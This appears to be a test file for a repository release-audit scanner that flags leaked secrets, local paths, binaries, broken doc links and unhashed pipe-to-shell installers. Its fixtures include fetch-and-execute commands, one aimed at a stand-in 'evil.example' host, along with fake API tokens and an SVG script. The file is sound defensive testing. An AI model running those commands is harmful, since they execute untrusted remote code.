import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { afterEach, describe, test } from "node:test";
import { fileURLToPath } from "node:url";
import { auditPublicRelease, REGISTERED_ASSETS, resolveGitBinary } from "./audit-public-release.mjs";

const tempDirs = [];

afterEach(() => {
  for (const dir of tempDirs.splice(0)) {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

function createTempRepo(files) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "avw-pub-audit-"));
  tempDirs.push(dir);
  const gitBin = resolveGitBinary();
  execFileSync(gitBin, ["init", "-q"], { cwd: dir });
  execFileSync(gitBin, ["config", "core.autocrlf", "false"], { cwd: dir });
  const paths = [];
  for (const [relPath, content] of Object.entries(files)) {
    const absPath = path.join(dir, ...relPath.split("/"));
    fs.mkdirSync(path.dirname(absPath), { recursive: true });
    fs.writeFileSync(absPath, content);
    paths.push(relPath);
  }
  execFileSync(gitBin, ["add", "-f", "--", ...paths], { cwd: dir });
  return dir;
}

describe("audit-public-release (PUB-01 ~ PUB-07)", () => {
  test("clean repo with valid docs, registered assets, and synthetic test placeholders passes", () => {
    const dir = createTempRepo({
      ".gitignore": [".avw/", ".libtv/", "docs/" + "local-only/"].join("\n"),
      "README.md": "# Title\n\nSee [Guide](docs/zh/guide.md).\n",
      "docs/zh/guide.md": [
        "# Guide",
        "",
        "Rule example in inline code: `file://` and `vscode://`.",
        "",
        "```bash",
        "echo '[ignore](file:///tmp/in-code-fence.md)'",
        "```",
        "",
        "Valid link: [Target](./target.md).",
      ].join("\n"),
      "docs/zh/target.md": "# Target\n",
      "src/mcp.ts": 'export const uri = "ai-video-workflow://project/summary";\n',
      "tests/settings.test.ts": [
        'const win = "C:\\\\' + 'Users\\\\u\\\\AppData\\\\Roaming";',
        'const nix = "/home/" + "u/.config";',
        'const url = "https://user:pass@" + "api.deepseek.example/v1";',
      ].join("\n"),
      "apps/desktop/src/ui/assets/all-references-fan.png": Buffer.from([0x89, 0x50, 0x4e, 0x47]),
    });

    const res = auditPublicRelease({ rootDir: dir });
    assert.equal(res.ok, true);
    assert.equal(res.blocking.length, 0);
    assert.equal(res.deferred.length, 0);
  });

  test("PUB-01 blocks machine-local paths in source/docs and non-placeholder usernames in tests", () => {
    const dir = createTempRepo({
      "src/a.ts": 'export const p = "E:\\\\' + 'software\\\\media";\n',
      "src/b.ts": 'export const h = "/Users/' + 'alice/workspace";\n',
      "src/c.ts": 'export const app = "AppData\\\\' + 'Local\\\\JianyingPro";\n',
      "src/d.ts": 'export const u = "C:\\\\' + 'Users\\\\u\\\\AppData\\\\Roaming";\n',
      "tests/bad.test.ts": 'const realUser = "C:\\\\' + 'Users\\\\alice\\\\AppData\\\\Local";\n',
    });

    const res = auditPublicRelease({ rootDir: dir });
    assert.equal(res.ok, false);
    const rules = res.blocking.filter((f) => f.rule === "PUB-01");
    assert.equal(rules.length >= 5, true);
    assert.deepEqual(
      new Set(rules.map((f) => f.file)),
      new Set(["src/a.ts", "src/b.ts", "src/c.ts", "src/d.ts", "tests/bad.test.ts"])
    );
  });

  test("PUB-02 blocks private blacklist references and tracked .cranefilm/.avw/.libtv paths while honoring whitelist", () => {
    const dir = createTempRepo({
      ".gitignore": [".cranefilm/", ".avw/", ".libtv/", "docs/" + "local-only/"].join("\n"),
      "packs/official-ai-video/checks/link-rules.yaml": 'forbiddenPrefixes:\n  - "file://"\n',
      "src/bad1.ts": 'const r = "docs/' + 'local-only/secret.md";\n',
      "src/bad2.ts": 'const r = "Echo' + 'Frame";\n',
      "src/bad3.ts": 'const r = "Mi' + 'mosa";\n',
      ".cranefilm/state.json": "{}\n",
      ".avw/state.json": "{}\n",
      ".libtv/state.json": "{}\n",
    });

    const res = auditPublicRelease({ rootDir: dir });
    assert.equal(res.ok, false);
    const pub02 = res.blocking.filter((f) => f.rule === "PUB-02");
    assert.deepEqual(
      new Set(pub02.map((f) => f.file)),
      new Set(["src/bad1.ts", "src/bad2.ts", "src/bad3.ts", ".cranefilm/state.json", ".avw/state.json", ".libtv/state.json"])
    );
  });

  test("PUB-03 blocks tokens, private keys, and real credential URLs while allowing placeholder hosts", () => {
    const dir = createTempRepo({
      "src/secrets.ts": [
        'const a = "' + "sk-" + "A1b2C3d4E5f6G7h8I9j0K1" + '";',
        'const b = "' + "AIza" + "SyB1234567890abcdefghijklmnopqr" + '";',
        'const c = "' + "ghp_" + "A1b2C3d4E5f6G7h8I9j0" + '";',
        'const d = "' + "-----BEGIN " + "PRIVATE KEY-----" + '";',
        'const e = "https://admin:pass123@' + 'internal-gateway.company.com/api";',
      ].join("\n"),
      "tests/placeholders.test.ts": [
        'const u1 = "https://user:pass@' + '127.0.0.1:8080/v1";',
        'const u2 = "https://user:pass@' + 'localhost/v1";',
        'const u3 = "https://user:pass@' + 'example.com/v1";',
        'const u4 = "https://user:pass@' + 'gw.invalid/v1";',
      ].join("\n"),
    });

    const res = auditPublicRelease({ rootDir: dir });
    assert.equal(res.ok, false);
    const pub03 = res.blocking.filter((f) => f.rule === "PUB-03");
    assert.equal(pub03.length, 5);
    assert.equal(pub03.every((f) => f.file === "src/secrets.ts"), true);
  });

  test("PUB-04 blocks precompiled binaries and internal stage docs", () => {
    const dir = createTempRepo({
      "apps/cli/vendor/tool.exe": Buffer.from([0x4d, 0x5a]),
      "FIX_PLAN.md": "# Internal\n",
      "apps/desktop/docs/manual.md": "# Internal\n",
    });

    const res = auditPublicRelease({ rootDir: dir });
    assert.equal(res.ok, false);
    const pub04 = res.blocking.filter((f) => f.rule === "PUB-04");
    assert.deepEqual(
      new Set(pub04.map((f) => f.file)),
      new Set(["apps/cli/vendor/tool.exe", "FIX_PLAN.md", "apps/desktop/docs/manual.md"])
    );
  });

  test("PUB-05 blocks unhashed remote pipe install scripts except scanner and self-test", () => {
    const dir = createTempRepo({
      "src/install.ts": [
        'const ps = "Invoke-WebRequest https://x.test/a.ps1 | Invoke-' + 'Expression";',
        'const sh = "curl -fsSL https://x.test/a.sh | ' + 'bash";',
      ].join("\n"),
      "scripts/audit-public-release.mjs": '// scanner itself: Invoke-' + 'Expression\n',
      "scripts/audit-public-release.test.mjs": '// test itself: Invoke-' + 'Expression\n',
    });

    const res = auditPublicRelease({ rootDir: dir });
    assert.equal(res.ok, false);
    const pub05 = res.blocking.filter((f) => f.rule === "PUB-05");
    assert.equal(pub05.length, 2);
    assert.equal(pub05.every((f) => f.file === "src/install.ts"), true);
  });

  test("PUB-06 blocks forbidden link schemes and missing local doc targets", () => {
    const dir = createTempRepo({
      "docs/zh/index.md": [
        "[missing](./not-found.md)",
        "[file](file:///C:/foo.md)",
        "[ide](vscode://file/foo.md)",
        "[cursor](cursor://file/foo.md)",
        "[priv](../local-only/secret.md)",
      ].join("\n"),
    });

    const res = auditPublicRelease({ rootDir: dir });
    assert.equal(res.ok, false);
    const pub06 = res.blocking.filter((f) => f.rule === "PUB-06");
    assert.equal(pub06.length, 5);
  });

  test("PUB-07 blocks unregistered media/font assets and allows registered assets", () => {
    const registeredKey = Object.keys(REGISTERED_ASSETS)[0];
    const dir = createTempRepo({
      [registeredKey]: Buffer.from([0x89, 0x50, 0x4e, 0x47]),
      "docs/zh/new-unregistered.png": Buffer.from([0x89, 0x50, 0x4e, 0x47]),
      "apps/desktop/src/ui/custom.woff2": Buffer.from([0x77, 0x4f, 0x46, 0x32]),
    });

    const res = auditPublicRelease({ rootDir: dir });
    assert.equal(res.ok, false);
    const pub07 = res.blocking.filter((f) => f.rule === "PUB-07");
    assert.deepEqual(
      new Set(pub07.map((f) => f.file)),
      new Set(["docs/zh/new-unregistered.png", "apps/desktop/src/ui/custom.woff2"])
    );
  });

  test("default mode defers AGENTS.md and docs/context-engineering/** while --strict blocks them", () => {
    const dir = createTempRepo({
      "AGENTS.md": 'local link: docs/' + 'local-only/plan.md\n',
      "docs/context-engineering/00-project-context.md": 'path: E:\\\\' + 'develop-G\\\\demo\n',
    });

    const defaultRes = auditPublicRelease({ rootDir: dir, strict: false });
    assert.equal(defaultRes.ok, true);
    assert.equal(defaultRes.blocking.length, 0);
    assert.equal(defaultRes.deferred.length, 2);

    const strictRes = auditPublicRelease({ rootDir: dir, strict: true });
    assert.equal(strictRes.ok, false);
    assert.equal(strictRes.deferred.length, 0);
    assert.equal(strictRes.blocking.length, 2);

    const scriptPath = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "audit-public-release.mjs");
    const defaultCli = execFileSync(process.execPath, [scriptPath, "--root", dir], { encoding: "utf8" });
    assert.match(defaultCli, /\[PASS\]/);
    assert.throws(() => {
      execFileSync(process.execPath, [scriptPath, "--root", dir, "--strict"], { stdio: "pipe" });
    });
  });

  test("R3 PUB-03 catches modern OpenAI/Anthropic/GitHub tokens and extra private key headers", () => {
    const dir = createTempRepo({
      "src/modern-secrets.ts": [
        'const a = "' + "sk-" + "proj-" + "A1b2C3d4E5f6G7h8I9j0_K1" + '";',
        'const b = "' + "sk-" + "svcacct-" + "A1b2C3d4E5f6G7h8I9j0-K1" + '";',
        'const c = "' + "sk-" + "ant-" + "api03_A1b2C3d4E5f6G7h8I9j0" + '";',
        'const d = "' + "github_" + "pat_" + "11ABCDEFG0123456789_abcd" + '";',
        'const e = "' + "ghr_" + "A1b2C3d4E5f6G7h8I9j0K1" + '";',
        'const f = "' + "-----BEGIN " + "ENCRYPTED PRIVATE KEY-----" + '";',
        'const g = "' + "-----BEGIN " + "DSA PRIVATE KEY-----" + '";',
        'const h = "' + "-----BEGIN " + "PGP PRIVATE KEY BLOCK-----" + '";',
      ].join("\n"),
    });

    const res = auditPublicRelease({ rootDir: dir });
    assert.equal(res.ok, false);
    const pub03 = res.blocking.filter((f) => f.rule === "PUB-03");
    assert.equal(pub03.length, 8);
  });

  test("R3 PUB-06 handles nested 4-backtick fences, case-insensitive forbidden targets, and encoded drive escapes", () => {
    const dir = createTempRepo({
      "docs/zh/guide.md": [
        "# Guide",
        "",
        "````markdown",
        "```bash",
        "echo '[inside](file:///tmp/nested.md)'",
        "```",
        "````",
        "",
        "[upper-priv](../../Docs/Local-Only/secret.md)",
        "[upper-fix](../../fix_plan.md)",
        "[upper-desktop](../../Apps/Desktop/Docs/manual.md)",
        "[encoded-drive](%44%3a/Windows/win.ini)",
      ].join("\n"),
    });

    const res = auditPublicRelease({ rootDir: dir });
    assert.equal(res.ok, false);
    const pub06 = res.blocking.filter((f) => f.rule === "PUB-06");
    assert.equal(pub06.length, 4);
    assert.equal(pub06.some((f) => f.message.includes("nested.md")), false);
    assert.equal(pub06.some((f) => f.message.includes("%44%3a")), true);
  });

  test("R3 readTextIfNotBinary skips symlinked tracked files", () => {
    const outsideDir = fs.mkdtempSync(path.join(os.tmpdir(), "avw-pub-outside-"));
    tempDirs.push(outsideDir);
    const outsideSecret = path.join(outsideDir, "secret.txt");
    fs.writeFileSync(outsideSecret, "const k = \"" + "sk-" + "proj-" + "A1b2C3d4E5f6G7h8I9j0_K1" + "\";\n");

    const dir = createTempRepo({
      "README.md": "# Ok\n",
    });
    const linkPath = path.join(dir, "linked.txt");
    let created = false;
    try {
      fs.symlinkSync(outsideSecret, linkPath, "file");
      created = true;
    } catch {
      // Unprivileged Windows environments may forbid file symlinks; skip assertion cleanly.
    }
    if (!created) return;

    const res = auditPublicRelease({ rootDir: dir, trackedFiles: ["README.md", "linked.txt"] });
    // Must not follow the symlink to read outsideSecret (no PUB-03 leak), and must block tracked symlinks (ZERO-SYMLINK).
    assert.equal(res.blocking.some((f) => f.file === "linked.txt" && f.rule === "PUB-03"), false);
    assert.equal(res.blocking.some((f) => f.file === "linked.txt" && f.rule === "ZERO-SYMLINK"), true);
    assert.equal(res.ok, false);
  });

  test("PUB-06 resolves VitePress docs/public/ root-relative assets while still blocking missing root assets", () => {
    const dir = createTempRepo({
      "docs/public/logo.svg": "<svg xmlns=\"http://www.w3.org/2000/svg\" viewBox=\"0 0 16 16\"></svg>\n",
      "docs/en/index.md": "# Docs\n\n![Logo](/logo.svg)\n",
      "docs/zh/index.md": "# 文档\n\n![Logo](/logo.svg)\n\n![Broken](/missing.png)\n",
    });

    const res = auditPublicRelease({ rootDir: dir });
    assert.equal(res.ok, false);
    const pub06 = res.blocking.filter((f) => f.rule === "PUB-06");
    assert.equal(pub06.length, 1);
    assert.equal(pub06[0].file, "docs/zh/index.md");
    assert.equal(pub06[0].message.includes("/missing.png"), true);
    assert.equal(res.blocking.some((f) => f.rule === "PUB-07"), false);
  });

  test("REGISTERED_ASSETS includes all newly added public visual assets", () => {
    for (const assetPath of [
      ".github/assets/banner.png",
      ".github/assets/banner-zh.png",
      ".github/assets/logo.png",
      "apps/desktop/build/icon.png",
      "apps/desktop/src/ui/assets/logo.svg",
      "docs/public/logo.svg",
      "docs/en/contributors/assets/cranefilm-detailed-process.svg",
      "docs/zh/contributors/assets/cranefilm-detailed-process.svg",
    ]) {
      assert.equal(
        Object.prototype.hasOwnProperty.call(REGISTERED_ASSETS, assetPath),
        true,
        `Missing asset registration: ${assetPath}`
      );
    }
  });

  test("PUB-06 blocks root-relative parent traversals and internal docs/context-engineering or docs/plans targets", () => {
    const dir = createTempRepo({
      "README.md": "# Root\n",
      "docs/context-engineering/00-project-context.md": "# Internal Context\n",
      "docs/plans/secret-plan.md": "# Internal Plan\n",
      "docs/en/index.md": [
        "# English Docs",
        "",
        "[escape-ctx](/../context-engineering/00-project-context.md)",
        "[escape-readme](/../README.md)",
        "[direct-ctx](/context-engineering/00-project-context.md)",
        "[rel-ctx](../context-engineering/00-project-context.md)",
        "[rel-plan](../plans/secret-plan.md)",
      ].join("\n"),
    });

    const res = auditPublicRelease({ rootDir: dir });
    assert.equal(res.ok, false);
    const pub06 = res.blocking.filter((f) => f.rule === "PUB-06");
    assert.equal(pub06.length, 5);
    assert.equal(pub06.some((f) => f.message.includes("/../context-engineering/00-project-context.md")), true);
    assert.equal(pub06.some((f) => f.message.includes("/../README.md")), true);
    assert.equal(pub06.some((f) => f.message.includes("/context-engineering/00-project-context.md")), true);
    assert.equal(pub06.some((f) => f.message.includes("../context-engineering/00-project-context.md")), true);
    assert.equal(pub06.some((f) => f.message.includes("../plans/secret-plan.md")), true);
  });

  test("PUB-06 blocks VitePress root-relative links like /logo.svg or /en/desktop/ in root README.md", () => {
    const dir = createTempRepo({
      "docs/public/logo.svg": "<svg xmlns=\"http://www.w3.org/2000/svg\"></svg>\n",
      "docs/en/desktop/index.md": "# Desktop\n",
      "README.md": [
        "# Root README",
        "",
        "![Bad Logo](/logo.svg)",
        "[Bad Desktop](/en/desktop/)",
        "![Good Logo](docs/public/logo.svg)",
      ].join("\n"),
    });

    const res = auditPublicRelease({ rootDir: dir });
    assert.equal(res.ok, false);
    const pub06 = res.blocking.filter((f) => f.rule === "PUB-06");
    assert.equal(pub06.length, 2);
    assert.equal(pub06.every((f) => f.file === "README.md"), true);
    assert.equal(pub06.some((f) => f.message.includes("/logo.svg")), true);
    assert.equal(pub06.some((f) => f.message.includes("/en/desktop/")), true);
  });

  test("PUB-06 rejects links pointing to in-repo or out-of-repo symlink targets", () => {
    const outsideDir = fs.mkdtempSync(path.join(os.tmpdir(), "avw-pub-sym-outside-"));
    tempDirs.push(outsideDir);
    const outsideFile = path.join(outsideDir, "outside.md");
    fs.writeFileSync(outsideFile, "# Outside\n");

    const dir = createTempRepo({
      "docs/zh/real.md": "# Real\n",
      "docs/zh/index.md": [
        "# Docs",
        "",
        "[in-repo-symlink](./sym-in.md)",
        "[out-of-repo-symlink](./sym-out.md)",
      ].join("\n"),
    });

    const inLink = path.join(dir, "docs", "zh", "sym-in.md");
    const outLink = path.join(dir, "docs", "zh", "sym-out.md");
    let createdFileSymlinks = false;
    try {
      fs.symlinkSync(path.join(dir, "docs", "zh", "real.md"), inLink, "file");
      fs.symlinkSync(outsideFile, outLink, "file");
      createdFileSymlinks = true;
    } catch {
      // Unprivileged Windows without Developer Mode: fall back to directory junction test below.
    }

    if (createdFileSymlinks) {
      const res = auditPublicRelease({
        rootDir: dir,
        trackedFiles: ["docs/zh/real.md", "docs/zh/index.md"],
      });
      assert.equal(res.ok, false);
      const pub06 = res.blocking.filter((f) => f.rule === "PUB-06");
      assert.equal(pub06.length, 2);
      assert.equal(pub06.some((f) => f.message.includes("./sym-in.md")), true);
      assert.equal(pub06.some((f) => f.message.includes("./sym-out.md")), true);
      return;
    }

    const dirLink = path.join(dir, "docs", "zh", "symdir");
    fs.symlinkSync(outsideDir, dirLink, "junction");
    fs.writeFileSync(path.join(dir, "docs", "zh", "index.md"), "# Docs\n\n[dir-sym](./symdir/outside.md)\n");
    const res = auditPublicRelease({
      rootDir: dir,
      trackedFiles: ["docs/zh/real.md", "docs/zh/index.md"],
    });
    assert.equal(res.ok, false);
    const pub06 = res.blocking.filter((f) => f.rule === "PUB-06");
    assert.equal(pub06.length, 1);
    assert.equal(pub06[0].message.includes("./symdir/outside.md"), true);
  });

  test("PUB-06 covers public governance docs and .github/skills/**/*.md while excluding .vitepress artifacts", () => {
    const dir = createTempRepo({
      "CONTRIBUTING.md": "# Contributing\n\n[Dead](./missing-contributing-target.md)\n",
      "CONTRIBUTING.zh-CN.md": "# 贡献指南\n\n[死链](./missing-zh.md)\n",
      "CODE_OF_CONDUCT.md": "# CoC\n\n[Dead](./missing-coc.md)\n",
      "SECURITY.md": "# Security\n\n[Dead](./missing-sec.md)\n",
      "THIRD-PARTY-NOTICES.md": "# Notices\n\n[Dir](licenses/)\n[Dead](./missing-notice.md)\n",
      "licenses/MIT.txt": "MIT\n",
      "CHANGELOG.md": "# Changelog\n\n[Dead](./missing-changelog.md)\n",
      "docs/index.md": "---\nlayout: home\n---\n\n[Dead](./missing-home.md)\n",
      ".github/skills/x/SKILL.md": "---\nname: x\ndescription: demo\n---\n\n[Dead](./missing-skill.md)\n",
      "docs/.vitepress/dist/ignored.md": "[Ignored](./does-not-exist.md)\n",
    });

    const res = auditPublicRelease({ rootDir: dir });
    assert.equal(res.ok, false);
    const pub06 = res.blocking.filter((f) => f.rule === "PUB-06");
    assert.deepEqual(
      new Set(pub06.map((f) => f.file)),
      new Set([
        "CONTRIBUTING.md",
        "CONTRIBUTING.zh-CN.md",
        "CODE_OF_CONDUCT.md",
        "SECURITY.md",
        "THIRD-PARTY-NOTICES.md",
        "CHANGELOG.md",
        "docs/index.md",
        ".github/skills/x/SKILL.md",
      ])
    );
    assert.equal(pub06.some((f) => f.message.includes("licenses/")), false);
  });

  test("CF1 #4: ZERO-SYMLINK rejects tracked file inside symlinked/junctioned parent directory", () => {
    const dir = createTempRepo({
      "docs/zh/real.md": "# Real\n",
    });
    const fakeKey = "sk-" + "1234567890".repeat(3);
    const outsideDir = createTempRepo({
      "secret.md": `# Leak\n\nconst sk = '${fakeKey}';\n`,
    });
    const linkDir = path.join(dir, "docs", "zh", "extlink");
    const linkType = process.platform === "win32" ? "junction" : "dir";
    fs.symlinkSync(outsideDir, linkDir, linkType);

    const res = auditPublicRelease({
      rootDir: dir,
      trackedFiles: ["docs/zh/real.md", "docs/zh/extlink/secret.md"],
    });
    assert.equal(res.ok, false);
    assert.equal(
      res.blocking.some((f) => f.rule === "ZERO-SYMLINK" && f.file === "docs/zh/extlink/secret.md"),
      true
    );
    // Must not follow the directory link and scan secret.md contents as PUB-01/PUB-02
    assert.equal(res.blocking.some((f) => f.file === "docs/zh/extlink/secret.md" && f.rule !== "ZERO-SYMLINK"), false);
  });

  test("CF1 #5: isPublicDoc matches public doc paths case-insensitively", () => {
    const dir = createTempRepo({
      "README.MD": "# Readme\n\n[Dead](./missing-readme-link.md)\n",
      "DOCS/ZH/guide.MD": "# Guide\n\n[Dead](./missing-guide-link.md)\n",
      "DOCS/.VITEPRESS/dist/ignored.MD": "[Ignored](./missing-vp-link.md)\n",
    });

    const res = auditPublicRelease({
      rootDir: dir,
      trackedFiles: ["README.MD", "DOCS/ZH/guide.MD", "DOCS/.VITEPRESS/dist/ignored.MD"],
    });
    assert.equal(res.ok, false);
    const pub06Files = new Set(res.blocking.filter((f) => f.rule === "PUB-06").map((f) => f.file));
    assert.deepEqual(pub06Files, new Set(["README.MD", "DOCS/ZH/guide.MD"]));
  });

  test("U-109: expands PUB-07 assets (incl. icon.ico) and PUB-04 binary/archive/media dead zones", () => {
    assert.equal(
      Object.prototype.hasOwnProperty.call(REGISTERED_ASSETS, "apps/desktop/build/icon.ico"),
      true
    );

    const dir = createTempRepo({
      "apps/desktop/build/icon.ico": Buffer.from([0x00, 0x00, 0x01, 0x00]),
      "assets/unreg.ico": Buffer.from([0x00, 0x00, 0x01, 0x00]),
      "assets/unreg.gif": Buffer.from("GIF89a"),
      "assets/font.woff": Buffer.from("wOFF"),
      "native/addon.node": Buffer.from([0x7f, 0x45, 0x4c, 0x46]),
      "wasm/mod.wasm": Buffer.from([0x00, 0x61, 0x73, 0x6d]),
      "dist/archive.zip": Buffer.from([0x50, 0x4b, 0x03, 0x04]),
      "media/clip.mp4": Buffer.from([0x00, 0x00, 0x00, 0x18]),
      "docs/spec.pdf": Buffer.from("%PDF-1.7"),
    });

    const res = auditPublicRelease({ rootDir: dir });
    assert.equal(res.ok, false);
    const pub07Files = new Set(res.blocking.filter((f) => f.rule === "PUB-07").map((f) => f.file));
    const pub04Files = new Set(res.blocking.filter((f) => f.rule === "PUB-04").map((f) => f.file));
    assert.deepEqual(pub07Files, new Set(["assets/unreg.ico", "assets/unreg.gif", "assets/font.woff"]));
    assert.deepEqual(
      pub04Files,
      new Set(["native/addon.node", "wasm/mod.wasm", "dist/archive.zip", "media/clip.mp4", "docs/spec.pdf"])
    );
  });

  test("U-109: scans SVG assets as text for embedded scripts, event handlers, and leaked tokens", () => {
    const fakeSecret = "sk-" + "proj-" + "A1b2C3d4E5f6G7h8I9j0_K1";
    const dir = createTempRepo({
      "docs/public/logo.svg": [
        '<svg xmlns="http://www.w3.org/2000/svg">',
        `  <!-- ${fakeSecret} -->`,
        "  <script>alert(1)</script>",
        "</svg>",
      ].join("\n"),
      "apps/desktop/src/ui/assets/logo.svg": '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 16 16"></svg>\n',
    });

    const res = auditPublicRelease({ rootDir: dir });
    assert.equal(res.ok, false);
    assert.equal(res.blocking.some((f) => f.file === "docs/public/logo.svg" && f.rule === "PUB-05"), true);
    assert.equal(res.blocking.some((f) => f.file === "docs/public/logo.svg" && f.rule === "PUB-03"), true);
    assert.equal(res.blocking.some((f) => f.file === "apps/desktop/src/ui/assets/logo.svg"), false);
  });

  test("U-109: PUB-01 catches WSL, /root/, and non-test Windows dev dirs without false positives on test fixtures", () => {
    const wslReal = "/mnt/" + "c/Users/" + "alice/project";
    const wslPlaceholder = "/mnt/" + "c/Users/" + "example/demo";
    const rootPath = "/root/" + ".ssh/config";
    const winDevDir = "E:" + "/workspace/demo-film";
    const winRepoDir = "C:" + "\\\\repo\\\\demo";

    const dir = createTempRepo({
      "src/a.ts": `export const a = "${wslReal}";\n`,
      "src/b.ts": `export const b = "${rootPath}";\n`,
      "src/c.ts": `export const c = "${winDevDir}";\n`,
      "tests/fixture.test.ts": [
        `const p1 = "${winDevDir}";`,
        `const p2 = "${winRepoDir}";`,
        `const p3 = "${wslPlaceholder}";`,
      ].join("\n"),
      "tests/bad-wsl.test.ts": `const p = "${wslReal}";\n`,
    });

    const res = auditPublicRelease({ rootDir: dir });
    assert.equal(res.ok, false);
    const pub01Files = new Set(res.blocking.filter((f) => f.rule === "PUB-01").map((f) => f.file));
    assert.deepEqual(pub01Files, new Set(["src/a.ts", "src/b.ts", "src/c.ts", "tests/bad-wsl.test.ts"]));
  });

  test("U-109: PUB-02 blocks .env, private key files, internal plans, and OS junk while allowing .env.example", () => {
    const dir = createTempRepo({
      ".env": "SECRET=1\n",
      ".env.local": "SECRET=2\n",
      ".env.example": "EXAMPLE_KEY=placeholder\n",
      "certs/server.pem": "CERT\n",
      "certs/private.key": "KEY\n",
      ".mimosa/cache.json": "{}\n",
      "docs/plans/roadmap.md": "# Roadmap\n",
      "docs/context-engineering/record/log.md": "# Log\n",
      "SOUL.md": "# Soul\n",
      ".DS_Store": "junk\n",
      "Thumbs.db": "junk\n",
    });

    const res = auditPublicRelease({ rootDir: dir, strict: true });
    assert.equal(res.ok, false);
    const pub02Files = new Set(res.blocking.filter((f) => f.rule === "PUB-02").map((f) => f.file));
    assert.equal(pub02Files.has(".env.example"), false);
    assert.deepEqual(
      pub02Files,
      new Set([
        ".env",
        ".env.local",
        "certs/server.pem",
        "certs/private.key",
        ".mimosa/cache.json",
        "docs/plans/roadmap.md",
        "docs/context-engineering/record/log.md",
        "SOUL.md",
        ".DS_Store",
        "Thumbs.db",
      ])
    );
  });

  test("U-109: PUB-05 avoids Markdown backtick table false positives while catching PowerShell fenced continuations", () => {
    const dir = createTempRepo({
      "docs/zh/table.md": [
        "# Tools",
        "",
        "Use `curl`",
        "| bash | supported |",
      ].join("\n"),
      "docs/zh/bad-ps.md": [
        "# Bad",
        "",
        "```pwsh",
        "iwr https://evil.example/a.ps1 `",
        "  | iex",
        "```",
      ].join("\n"),
    });

    const res = auditPublicRelease({ rootDir: dir });
    assert.equal(res.ok, false);
    const pub05Files = new Set(res.blocking.filter((f) => f.rule === "PUB-05").map((f) => f.file));
    assert.deepEqual(pub05Files, new Set(["docs/zh/bad-ps.md"]));
  });

  test("U-109: PUB-06 covers WORKFLOW_OVERVIEW/PR template/packs/examples, multiline HTML, and exact-case tracked targets", () => {
    const dir = createTempRepo({
      "WORKFLOW_OVERVIEW.md": "# Overview\n\n[Dead](./missing-overview.md)\n",
      ".github/PULL_REQUEST_TEMPLATE.md": "# PR\n\n[Dead](./missing-pr.md)\n",
      "packs/demo/guide.md": "# Pack\n\n[Dead](./missing-pack.md)\n",
      "examples/demo/README.md": "# Example\n\n[Dead](./missing-example.md)\n",
      "docs/zh/target.md": "# Target\n",
      "docs/zh/multiline.md": [
        "# Multi",
        "",
        "<a",
        '  href="./missing-multi.md"',
        ">Broken</a>",
        "<img",
        '  src="./missing-img.png"',
        ">",
        "<a",
        '  href="./target.md"',
        ">Valid</a>",
      ].join("\n"),
      "docs/zh/untracked-link.md": "# Untracked\n\n[OnlyDisk](./only-on-disk.md)\n",
      "docs/zh/wrong-case.md": "# Case\n\n[WrongCase](./Target.md)\n",
    });

    // Exists on disk, but intentionally NOT added to git index (trackedFiles).
    fs.writeFileSync(path.join(dir, "docs", "zh", "only-on-disk.md"), "# Local Only\n");

    const res = auditPublicRelease({ rootDir: dir });
    assert.equal(res.ok, false);
    const pub06 = res.blocking.filter((f) => f.rule === "PUB-06");
    const pub06Files = new Set(pub06.map((f) => f.file));
    assert.deepEqual(
      pub06Files,
      new Set([
        "WORKFLOW_OVERVIEW.md",
        ".github/PULL_REQUEST_TEMPLATE.md",
        "packs/demo/guide.md",
        "examples/demo/README.md",
        "docs/zh/multiline.md",
        "docs/zh/untracked-link.md",
        "docs/zh/wrong-case.md",
      ])
    );
    const multilineFindings = pub06.filter((f) => f.file === "docs/zh/multiline.md");
    assert.equal(multilineFindings.length, 2);
    assert.equal(multilineFindings.some((f) => f.message.includes("./missing-multi.md")), true);
    assert.equal(multilineFindings.some((f) => f.message.includes("./missing-img.png")), true);
  });
});
